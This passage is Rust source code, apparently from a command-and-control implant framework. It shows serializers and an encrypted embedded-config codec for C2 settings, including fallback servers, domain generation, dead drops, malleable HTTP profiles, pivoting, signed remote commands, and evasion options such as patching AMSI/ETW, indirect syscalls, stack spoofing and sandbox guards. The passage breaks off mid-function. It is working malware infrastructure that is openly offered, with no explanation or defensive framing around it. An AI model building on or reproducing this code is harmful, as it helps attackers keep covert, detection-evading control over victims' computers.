                    host: s.next_element()?.ok_or_else(truncated)?,
                    port: s.next_element()?.ok_or_else(truncated)?,
                    transport: s.next_element()?.unwrap_or_default(),
                    profile: s.next_element()?.unwrap_or_default(),
                    proxy: s.next_element()?.unwrap_or_default(),
                    priority: s.next_element()?.unwrap_or_default(),
                    weight: s.next_element()?.unwrap_or_else(default_weight),
                    max_failures: s.next_element()?.unwrap_or_else(default_max_failures),
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for FallbackStrategy {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        serializer.serialize_u8(match self {
            FallbackStrategy::RoundRobin => 0,
            FallbackStrategy::Random => 1,
            FallbackStrategy::Priority => 2,
            FallbackStrategy::Failover => 3,
        })
    }
}

impl<'de> Deserialize<'de> for FallbackStrategy {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = FallbackStrategy;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("u8") }
            fn visit_u8<E: de::Error>(self, v: u8) -> Result<Self::Value, E> {
                Ok(match v {
                    0 => FallbackStrategy::RoundRobin,
                    1 => FallbackStrategy::Random,
                    2 => FallbackStrategy::Priority,
                    3 => FallbackStrategy::Failover,
                    _ => return Err(bad_variant()),
                })
            }
            fn visit_u64<E: de::Error>(self, v: u64) -> Result<Self::Value, E> {
                if v <= u8::MAX as u64 { self.visit_u8(v as u8) } else { Err(bad_variant()) }
            }
            fn visit_i64<E: de::Error>(self, v: i64) -> Result<Self::Value, E> {
                if v >= 0 && v <= u8::MAX as i64 { self.visit_u8(v as u8) } else { Err(bad_variant()) }
            }
        }
        deserializer.deserialize_u8(V)
    }
}

impl Serialize for FallbackConfig {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.endpoints)?;
        seq.serialize_element(&self.strategy)?;
        seq.serialize_element(&self.dead_time_secs)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for FallbackConfig {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = FallbackConfig;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(FallbackConfig {
                    endpoints: s.next_element()?.unwrap_or_default(),
                    strategy: s.next_element()?.unwrap_or_default(),
                    dead_time_secs: s.next_element()?.unwrap_or_else(default_dead_time),
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for DgaConfig {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.seed)?;
        seq.serialize_element(&self.window_secs)?;
        seq.serialize_element(&self.count)?;
        seq.serialize_element(&self.tlds)?;
        seq.serialize_element(&self.max_failures_per_domain)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for DgaConfig {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = DgaConfig;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(DgaConfig {
                    seed: s.next_element()?.ok_or_else(truncated)?,
                    window_secs: s.next_element()?.unwrap_or_else(default_dga_window),
                    count: s.next_element()?.unwrap_or_else(default_dga_count),
                    tlds: s.next_element()?.unwrap_or_else(default_dga_tlds),
                    max_failures_per_domain: s.next_element()?.unwrap_or_else(default_dga_max_failures),
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for C2Config {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.transport)?;
        seq.serialize_element(&self.profile)?;
        seq.serialize_element(&self.proxy)?;
        seq.serialize_element(&self.fallback)?;
        seq.serialize_element(&self.server_public_key)?;
        seq.serialize_element(&self.hash_salt)?;
        seq.serialize_element(&self.c2_host)?;
        seq.serialize_element(&self.build_id)?;
        seq.serialize_element(&self.tunnel_port)?;
        seq.serialize_element(&self.sleep_interval)?;
        seq.serialize_element(&self.jitter_min)?;
        seq.serialize_element(&self.jitter_max)?;
        seq.serialize_element(&self.bloat_mb)?;
        seq.serialize_element(&self.debug)?;
        seq.serialize_element(&self.kill_date)?;
        seq.serialize_element(&self.challenge_key)?;
        seq.serialize_element(&self.sni_override)?;
        seq.serialize_element(&self.alpn_protocols)?;
        seq.serialize_element(&self.hibernation_mode)?;
        seq.serialize_element(&self.task_batch_size)?;
        seq.serialize_element(&self.dga)?;
        seq.serialize_element(&self.valid_parents)?;
        seq.serialize_element(&self.sleep_mask)?;
        seq.serialize_element(&self.indirect_syscalls)?;
        seq.serialize_element(&self.stack_spoof)?;
        seq.serialize_element(&self.patch_amsi_etw)?;
        seq.serialize_element(&self.heap_encrypt)?;
        seq.serialize_element(&self.guard_domain)?;
        seq.serialize_element(&self.guard_hostname)?;
        seq.serialize_element(&self.guard_hour_start)?;
        seq.serialize_element(&self.guard_hour_end)?;
        seq.serialize_element(&self.guard_no_system)?;
        seq.serialize_element(&self.auto_pivot_port)?;
        seq.serialize_element(&self.country)?;
        seq.serialize_element(&self.enroll_mode)?;
        seq.serialize_element(&self.dead_drop)?;
        seq.serialize_element(&self.update_health_timeout_secs)?;
        seq.serialize_element(&self.sandbox_policy)?;
        seq.serialize_element(&self.decoy_message)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for C2Config {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = C2Config;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(C2Config {
                    transport: s.next_element()?.unwrap_or_default(),
                    profile: s.next_element()?.unwrap_or_default(),
                    proxy: s.next_element()?.unwrap_or_default(),
                    fallback: s.next_element()?.unwrap_or_default(),
                    server_public_key: s.next_element()?.ok_or_else(truncated)?,
                    hash_salt: s.next_element()?.ok_or_else(truncated)?,
                    c2_host: s.next_element()?.ok_or_else(truncated)?,
                    build_id: s.next_element()?.ok_or_else(truncated)?,
                    tunnel_port: s.next_element()?.ok_or_else(truncated)?,
                    sleep_interval: s.next_element()?.ok_or_else(truncated)?,
                    jitter_min: s.next_element()?.ok_or_else(truncated)?,
                    jitter_max: s.next_element()?.ok_or_else(truncated)?,
                    bloat_mb: s.next_element()?.unwrap_or_default(),
                    debug: s.next_element()?.unwrap_or_default(),
                    kill_date: s.next_element()?.unwrap_or_default(),
                    challenge_key: s.next_element()?.unwrap_or_default(),
                    sni_override: s.next_element()?.unwrap_or_default(),
                    alpn_protocols: s.next_element()?.unwrap_or_default(),
                    hibernation_mode: s.next_element()?.unwrap_or_default(),
                    task_batch_size: s.next_element()?.unwrap_or_else(default_task_batch_size),
                    dga: s.next_element()?.unwrap_or_default(),
                    valid_parents: s.next_element()?.unwrap_or_default(),
                    sleep_mask: s.next_element()?.unwrap_or_else(default_sleep_mask),
                    indirect_syscalls: s.next_element()?.unwrap_or_else(default_true),
                    stack_spoof: s.next_element()?.unwrap_or_else(default_true),
                    patch_amsi_etw: s.next_element()?.unwrap_or_else(default_true),
                    heap_encrypt: s.next_element()?.unwrap_or_else(default_true),
                    guard_domain: s.next_element()?.unwrap_or_default(),
                    guard_hostname: s.next_element()?.unwrap_or_default(),
                    guard_hour_start: s.next_element()?.unwrap_or_default(),
                    guard_hour_end: s.next_element()?.unwrap_or_default(),
                    guard_no_system: s.next_element()?.unwrap_or_default(),
                    auto_pivot_port: s.next_element()?.unwrap_or_default(),
                    country: s.next_element()?.unwrap_or_default(),
                    enroll_mode: s.next_element()?.unwrap_or_default(),
                    dead_drop: s.next_element()?.unwrap_or_default(),
                    update_health_timeout_secs: s.next_element()?
                        .unwrap_or_else(default_update_health_timeout),
                    sandbox_policy: s.next_element()?.unwrap_or_default(),
                    decoy_message: s.next_element()?.unwrap_or_default(),
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for ClientHello {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.hostname)?;
        seq.serialize_element(&self.os)?;
        seq.serialize_element(&self.computer_id)?;
        seq.serialize_element(&self.exe_id)?;
        seq.serialize_element(&self.build_id)?;
        seq.serialize_element(&self.auth_hmac)?;
        seq.serialize_element(&self.reg_timestamp)?;
        seq.serialize_element(&self.interfaces)?;
        seq.serialize_element(&self.hibernation_mode)?;
        seq.serialize_element(&self.task_batch_size)?;
        seq.serialize_element(&self.country)?;
        seq.serialize_element(&self.enroll_pubkey)?;
        seq.serialize_element(&self.enroll_sig)?;
        seq.serialize_element(&self.dep_report)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for ClientHello {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = ClientHello;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(ClientHello {
                    hostname: s.next_element()?.ok_or_else(truncated)?,
                    os: s.next_element()?.ok_or_else(truncated)?,
                    computer_id: s.next_element()?.ok_or_else(truncated)?,
                    exe_id: s.next_element()?.ok_or_else(truncated)?,
                    build_id: s.next_element()?.ok_or_else(truncated)?,
                    auth_hmac: s.next_element()?.unwrap_or_default(),
                    reg_timestamp: s.next_element()?.unwrap_or_default(),
                    interfaces: s.next_element()?.unwrap_or_default(),
                    hibernation_mode: s.next_element()?.unwrap_or_default(),
                    task_batch_size: s.next_element()?.unwrap_or_else(default_task_batch_size),
                    country: s.next_element()?.unwrap_or_default(),
                    enroll_pubkey: s.next_element()?.unwrap_or_default(),
                    enroll_sig: s.next_element()?.unwrap_or_default(),
                    dep_report: s.next_element::<Option<DepReport>>()?.flatten(),
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for HandshakeChallenge {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.nonce)?;
        seq.serialize_element(&self.server_proof)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for HandshakeChallenge {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = HandshakeChallenge;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(HandshakeChallenge {
                    nonce: s.next_element()?.ok_or_else(truncated)?,
                    server_proof: s.next_element()?.ok_or_else(truncated)?,
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for HandshakeResponse {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.hmac)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for HandshakeResponse {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = HandshakeResponse;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(HandshakeResponse {
                    hmac: s.next_element()?.ok_or_else(truncated)?,
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for EnrollChallenge {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.nonce)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for EnrollChallenge {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = EnrollChallenge;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(EnrollChallenge {
                    nonce: s.next_element()?.ok_or_else(truncated)?,
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for EnrollResponse {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.pubkey)?;
        seq.serialize_element(&self.signature)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for EnrollResponse {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = EnrollResponse;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(EnrollResponse {
                    pubkey: s.next_element()?.ok_or_else(truncated)?,
                    signature: s.next_element()?.ok_or_else(truncated)?,
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for UpdateManifest {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.version)?;
        seq.serialize_element(&self.sha256)?;
        seq.serialize_element(&self.signature)?;
        seq.serialize_element(&self.target_os)?;
        seq.serialize_element(&self.target_arch)?;
        seq.serialize_element(&self.dep_abi)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for UpdateManifest {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = UpdateManifest;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(UpdateManifest {
                    version: s.next_element()?.ok_or_else(truncated)?,
                    sha256: s.next_element()?.ok_or_else(truncated)?,
                    signature: s.next_element()?.ok_or_else(truncated)?,
                    target_os: s.next_element()?.ok_or_else(truncated)?,
                    target_arch: s.next_element()?.ok_or_else(truncated)?,
                    dep_abi: s.next_element()?.ok_or_else(truncated)?,
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for DeadDropConfig {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.kind)?;
        seq.serialize_element(&self.urls)?;
        seq.serialize_element(&self.account)?;
        seq.serialize_element(&self.token)?;
        seq.serialize_element(&self.refresh_secs)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for DeadDropConfig {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = DeadDropConfig;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(DeadDropConfig {
                    kind: s.next_element()?.ok_or_else(truncated)?,
                    urls: s.next_element()?.unwrap_or_default(),
                    account: s.next_element()?.unwrap_or_default(),
                    token: s.next_element()?.unwrap_or_default(),
                    refresh_secs: s.next_element()?.unwrap_or_else(default_dead_drop_refresh),
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for SecuredCommand {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.session_id)?;
        seq.serialize_element(&self.counter)?;
        seq.serialize_element(&self.nonce)?;
        // RFC3339 string keeps the wire form identical to chrono's serde
        // representation and matches get_signable_bytes canonicalization.
        seq.serialize_element(&self.timestamp.to_rfc3339())?;
        seq.serialize_element(&self.command)?;
        seq.serialize_element(&self.signature)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for SecuredCommand {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = SecuredCommand;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                let session_id = s.next_element()?.ok_or_else(truncated)?;
                let counter = s.next_element()?.ok_or_else(truncated)?;
                let nonce = s.next_element()?.ok_or_else(truncated)?;
                let ts: String = s.next_element()?.ok_or_else(truncated)?;
                let timestamp = DateTime::parse_from_rfc3339(&ts)
                    .map_err(de::Error::custom)?
                    .with_timezone(&Utc);
                let command = s.next_element()?.ok_or_else(truncated)?;
                let signature = s.next_element()?.ok_or_else(truncated)?;
                Ok(SecuredCommand { session_id, counter, nonce, timestamp, command, signature })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for CommandResponse {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.request_id)?;
        seq.serialize_element(&self.output)?;
        seq.serialize_element(&self.error)?;
        seq.serialize_element(&self.exit_code)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for CommandResponse {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = CommandResponse;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(CommandResponse {
                    request_id: s.next_element()?.ok_or_else(truncated)?,
                    output: s.next_element()?.ok_or_else(truncated)?,
                    error: s.next_element()?.ok_or_else(truncated)?,
                    exit_code: s.next_element()?.ok_or_else(truncated)?,
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

impl Serialize for PivotFrame {
    fn serialize<S: serde::Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        let mut seq = serializer.serialize_seq(None)?;
        seq.serialize_element(&self.stream_id)?;
        seq.serialize_element(&self.destination)?;
        seq.serialize_element(&self.source)?;
        seq.serialize_element(&self.data)?;
        seq.serialize_element(&self.metadata)?;
        seq.end()
    }
}

impl<'de> Deserialize<'de> for PivotFrame {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        struct V;
        impl<'de> Visitor<'de> for V {
            type Value = PivotFrame;
            fn expecting(&self, f: &mut fmt::Formatter) -> fmt::Result { f.write_str("seq") }
            fn visit_seq<A: SeqAccess<'de>>(self, mut s: A) -> Result<Self::Value, A::Error> {
                Ok(PivotFrame {
                    stream_id: s.next_element()?.ok_or_else(truncated)?,
                    destination: s.next_element()?.ok_or_else(truncated)?,
                    source: s.next_element()?.ok_or_else(truncated)?,
                    data: s.next_element()?.ok_or_else(truncated)?,
                    metadata: s.next_element()?.unwrap_or_default(),
                })
            }
        }
        deserializer.deserialize_seq(V)
    }
}

// ── Packed binary embedded-config codec (no serde at rest) ──────────────────
//
// C2Config is embedded in the agent binary as an AES-256-GCM-encrypted blob
// produced by C2Config::pack() in the builder and consumed by
// C2Config::unpack() in the agent. Using a bespoke binary codec instead of
// JSON keeps even the encrypted-at-rest form free of serde machinery.
//
// Format: u8 version (0x01), then fields in struct declaration order.
// String -> u32 LE byte length + UTF-8 bytes
// Vec<u8> -> u32 LE byte length + raw bytes
// Vec<T> -> u32 LE element count + packed elements
// bool / u8 -> 1 byte (bool strictly 0 or 1)
// u16/u32/u64 -> LE bytes; usize is stored as u64; i64 as LE bytes
// Option<T> -> tag byte 0/1 (+ packed payload when 1)
// unpack is strict: any truncation, bad tag, or trailing byte => None.
//
// Versions:
// 0x01 - fields up to auto_pivot_port (33 elements).
// 0x02 - appends country, enroll_mode, dead_drop, update_health_timeout_secs.
// 0x03 - appends sandbox_policy, decoy_message (builder-baked decoy override).
// unpack accepts all versions; older blobs get the new fields' defaults (None).

const CONFIG_PACK_VERSION: u8 = 0x03;
const CONFIG_PACK_VERSION_V1: u8 = 0x01;

fn pack_str(out: &mut Vec<u8>, s: &str) {
    out.extend_from_slice(&(s.len() as u32).to_le_bytes());
    out.extend_from_slice(s.as_bytes());
}

fn pack_bytes(out: &mut Vec<u8>, b: &[u8]) {
    out.extend_from_slice(&(b.len() as u32).to_le_bytes());
    out.extend_from_slice(b);
}

fn pack_str_vec(out: &mut Vec<u8>, v: &[String]) {
    out.extend_from_slice(&(v.len() as u32).to_le_bytes());
    for s in v { pack_str(out, s); }
}

fn take<'a>(cur: &mut &'a [u8], n: usize) -> Option<&'a [u8]> {
    if cur.len() < n { return None; }
    let (head, tail) = cur.split_at(n);
    *cur = tail;
    Some(head)
}

fn take_u8(cur: &mut &[u8]) -> Option<u8> {
    Some(take(cur, 1)?[0])
}

fn take_bool(cur: &mut &[u8]) -> Option<bool> {
    match take_u8(cur)? {
        0 => Some(false),
        1 => Some(true),
        _ => None,
    }
}

fn take_u16(cur: &mut &[u8]) -> Option<u16> {
    let b = take(cur, 2)?;
    Some(u16::from_le_bytes([b[0], b[1]]))
}

fn take_u32(cur: &mut &[u8]) -> Option<u32> {
    let b = take(cur, 4)?;
    Some(u32::from_le_bytes([b[0], b[1], b[2], b[3]]))
}

fn take_u64(cur: &mut &[u8]) -> Option<u64> {
    let b = take(cur, 8)?;
    Some(u64::from_le_bytes([b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]]))
}

fn take_i64(cur: &mut &[u8]) -> Option<i64> {
    let b = take(cur, 8)?;
    Some(i64::from_le_bytes([b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]]))
}

fn take_str(cur: &mut &[u8]) -> Option<String> {
    let len = take_u32(cur)? as usize;
    let b = take(cur, len)?;
    String::from_utf8(b.to_vec()).ok()
}

fn take_bytes(cur: &mut &[u8]) -> Option<Vec<u8>> {
    let len = take_u32(cur)? as usize;
    Some(take(cur, len)?.to_vec())
}

fn take_str_vec(cur: &mut &[u8]) -> Option<Vec<String>> {
    let n = take_u32(cur)? as usize;
    // Cap pre-allocation: a corrupt count must not trigger a huge alloc
    // before the first element parse fails.
    let mut v = Vec::with_capacity(n.min(4096));
    for _ in 0..n { v.push(take_str(cur)?); }
    Some(v)
}

impl TransportProtocol {
    fn pack_into(&self, out: &mut Vec<u8>) {
        out.push(match self {
            TransportProtocol::Tls => 0,
            TransportProtocol::TcpPlain => 1,
            TransportProtocol::NamedPipe => 2,
            TransportProtocol::Http => 3,
            TransportProtocol::Https => 4,
            TransportProtocol::Wss => 5,
        });
    }

    fn take_from(cur: &mut &[u8]) -> Option<Self> {
        Some(match take_u8(cur)? {
            0 => TransportProtocol::Tls,
            1 => TransportProtocol::TcpPlain,
            2 => TransportProtocol::NamedPipe,
            3 => TransportProtocol::Http,
            4 => TransportProtocol::Https,
            5 => TransportProtocol::Wss,
            _ => return None,
        })
    }
}

impl FallbackStrategy {
    fn pack_into(&self, out: &mut Vec<u8>) {
        out.push(match self {
            FallbackStrategy::RoundRobin => 0,
            FallbackStrategy::Random => 1,
            FallbackStrategy::Priority => 2,
            FallbackStrategy::Failover => 3,
        });
    }

    fn take_from(cur: &mut &[u8]) -> Option<Self> {
        Some(match take_u8(cur)? {
            0 => FallbackStrategy::RoundRobin,
            1 => FallbackStrategy::Random,
            2 => FallbackStrategy::Priority,
            3 => FallbackStrategy::Failover,
            _ => return None,
        })
    }
}

impl ProxyConfig {
    fn pack_into(&self, out: &mut Vec<u8>) {
        out.push(self.use_system as u8);
        pack_str(out, &self.url);
        pack_str(out, &self.username);
        pack_str(out, &self.password);
    }

    fn take_from(cur: &mut &[u8]) -> Option<Self> {
        Some(Self {
            use_system: take_bool(cur)?,
            url: take_str(cur)?,
            username: take_str(cur)?,
            password: take_str(cur)?,
        })
    }
}

impl TransformStep {
    fn pack_into(&self, out: &mut Vec<u8>) {
        match self {
            TransformStep::Base64 => out.push(0),
            TransformStep::Hex => out.push(1),
            TransformStep::Mask(key) => { out.push(2); pack_bytes(out, key); }
            TransformStep::Prepend(p) => { out.push(3); pack_str(out, p); }
            TransformStep::Append(p) => { out.push(4); pack_str(out, p); }
        }
    }

    fn take_from(cur: &mut &[u8]) -> Option<Self> {
        Some(match take_u8(cur)? {
            0 => TransformStep::Base64,
            1 => TransformStep::Hex,
            2 => TransformStep::Mask(take_bytes(cur)?),
            3 => TransformStep::Prepend(take_str(cur)?),
            4 => TransformStep::Append(take_str(cur)?),
            _ => return None,
        })
    }
}

impl HttpBlock {
    fn pack_into(&self, out: &mut Vec<u8>) {
        pack_str_vec(out, &self.uris);
        out.extend_from_slice(&(self.headers.len() as u32).to_le_bytes());
        for (k, v) in &self.headers {
            pack_str(out, k);
            pack_str(out, v);
        }
        out.extend_from_slice(&(self.data_transform.len() as u32).to_le_bytes());
        for step in &self.data_transform {
            step.pack_into(out);
        }
    }

    fn take_from(cur: &mut &[u8]) -> Option<Self> {
        let uris = take_str_vec(cur)?;
        let hn = take_u32(cur)? as usize;
        let mut headers = HashMap::with_capacity(hn.min(4096));
        for _ in 0..hn {
            let k = take_str(cur)?;
            let v = take_str(cur)?;
            headers.insert(k, v);
        }
        let dn = take_u32(cur)? as usize;
        let mut data_transform = Vec::with_capacity(dn.min(4096));
        for _ in 0..dn {
            data_transform.push(TransformStep::take_from(cur)?);
        }
        Some(Self { uris, headers, data_transform })
    }
}

impl MalleableProfile {
    fn pack_into(&self, out: &mut Vec<u8>) {
        pack_str(out, &self.name);
        pack_str(out, &self.user_agent);
        self.http_get.pack_into(out);
        self.http_post.pack_into(out);
        out.push(self.format_http as u8);
    }

    fn take_from(cur: &mut &[u8]) -> Option<Self> {
        Some(Self {
            name: take_str(cur)?,
            user_agent: take_str(cur)?,
            http_get: HttpBlock::take_from(cur)?,
            http_post: HttpBlock::take_from(cur)?,
            format_http: take_bool(cur)?,
        })
    }
}

impl FallbackEndpoint {
    fn pack_into(&self, out: &mut Vec<u8>) {
        pack_str(out, &self.host);
        out.extend_from_slice(&self.port.to_le_bytes());
        self.transport.pack_into(out);
        match &self.profile {
            None => out.push(0),
            Some(p) => { out.push(1); p.pack_into(out); }
        }
        match &self.proxy {
            None => out.push(0),
            Some(p) => { out.push(1); p.pack_into(out); }
        }
        out.extend_from_slice(&self.priority.to_le_bytes());
        out.extend_from_slice(&self.weight.to_le_bytes());
        out.extend_from_slice(&self.max_failures.to_le_bytes());
    }

    fn take_from(cur: &mut &[u8]) -> Option<Self> {
        Some(Self {
            host: take_str(cur)?,
            port: take_u16(cur)?,
            transport: TransportProtocol::take_from(cur)?,
            profile: match take_u8(cur)? {
                0 => None,
                1 => Some(MalleableProfile::take_from(cur)?),
                _ => return None,
            },
            proxy: match take_u8(cur)? {
                0 => None,
                1 => Some(ProxyConfig::take_from(cur)?),
                _ => return None,
            },
            priority: take_u32(cur)?,
            weight: take_u32(cur)?,
            max_failures: take_u32(cur)?,
        })
    }
}

impl FallbackConfig {
    fn pack_into(&self, out: &mut Vec<u8>) {
        out.extend_from_slice(&(self.endpoints.len() as u32).to_le_bytes());
        for ep in &self.endpoints {
            ep.pack_into(out);
        }
        self.strategy.pack_into(out);
        out.extend_from_slice(&self.dead_time_secs.to_le_bytes());
    }

    fn take_from(cur: &mut &[u8]) -> Option<Self> {
        let n = take_u32(cur)? as usize;
        let mut endpoints = Vec::with_capacity(n.min(4096));
        for _ in 0..n {
            endpoints.push(FallbackEndpoint::take_from(cur)?);
        }
        Some(Self {
            endpoints,
            strategy: FallbackStrategy::take_from(cur)?,
            dead_time_secs: take_u64(cur)?,
        })
    }
}

impl DeadDropConfig {
    fn pack_into(&self, out: &mut Vec<u8>) {
        pack_str(out, &self.kind);
        pack_str_vec(out, &self.urls);
        pack_str(out, &self.account);
        pack_str(out, &self.token);
        out.extend_from_slice(&self.refresh_secs.to_le_bytes());
    }

    fn take_from(cur: &mut &[u8]) -> Option<Self> {
        Some(Self {
            kind: take_str(cur)?,
            urls: take_str_vec(cur)?,
            account: take_str(cur)?,
            token: take_str(cur)?,
            refresh_secs: take_u64(cur)?,
        })
    }
}

impl DgaConfig {
    fn pack_into(&self, out: &mut Vec<u8>) {
        out.extend_from_slice(&self.seed.to_le_bytes());
        out.extend_from_slice(&self.window_secs.to_le_bytes());
        out.extend_from_slice(&self.count.to_le_bytes());
        pack_str_vec(out, &self.tlds);
        out.extend_from_slice(&self.max_failures_per_domain.to_le_bytes());
    }

    fn take_from(cur: &mut &[u8]) -> Option<Self> {
        Some(Self {
            seed: take_u64(cur)?,
            window_secs: take_u64(cur)?,
            count: take_u32(cur)?,
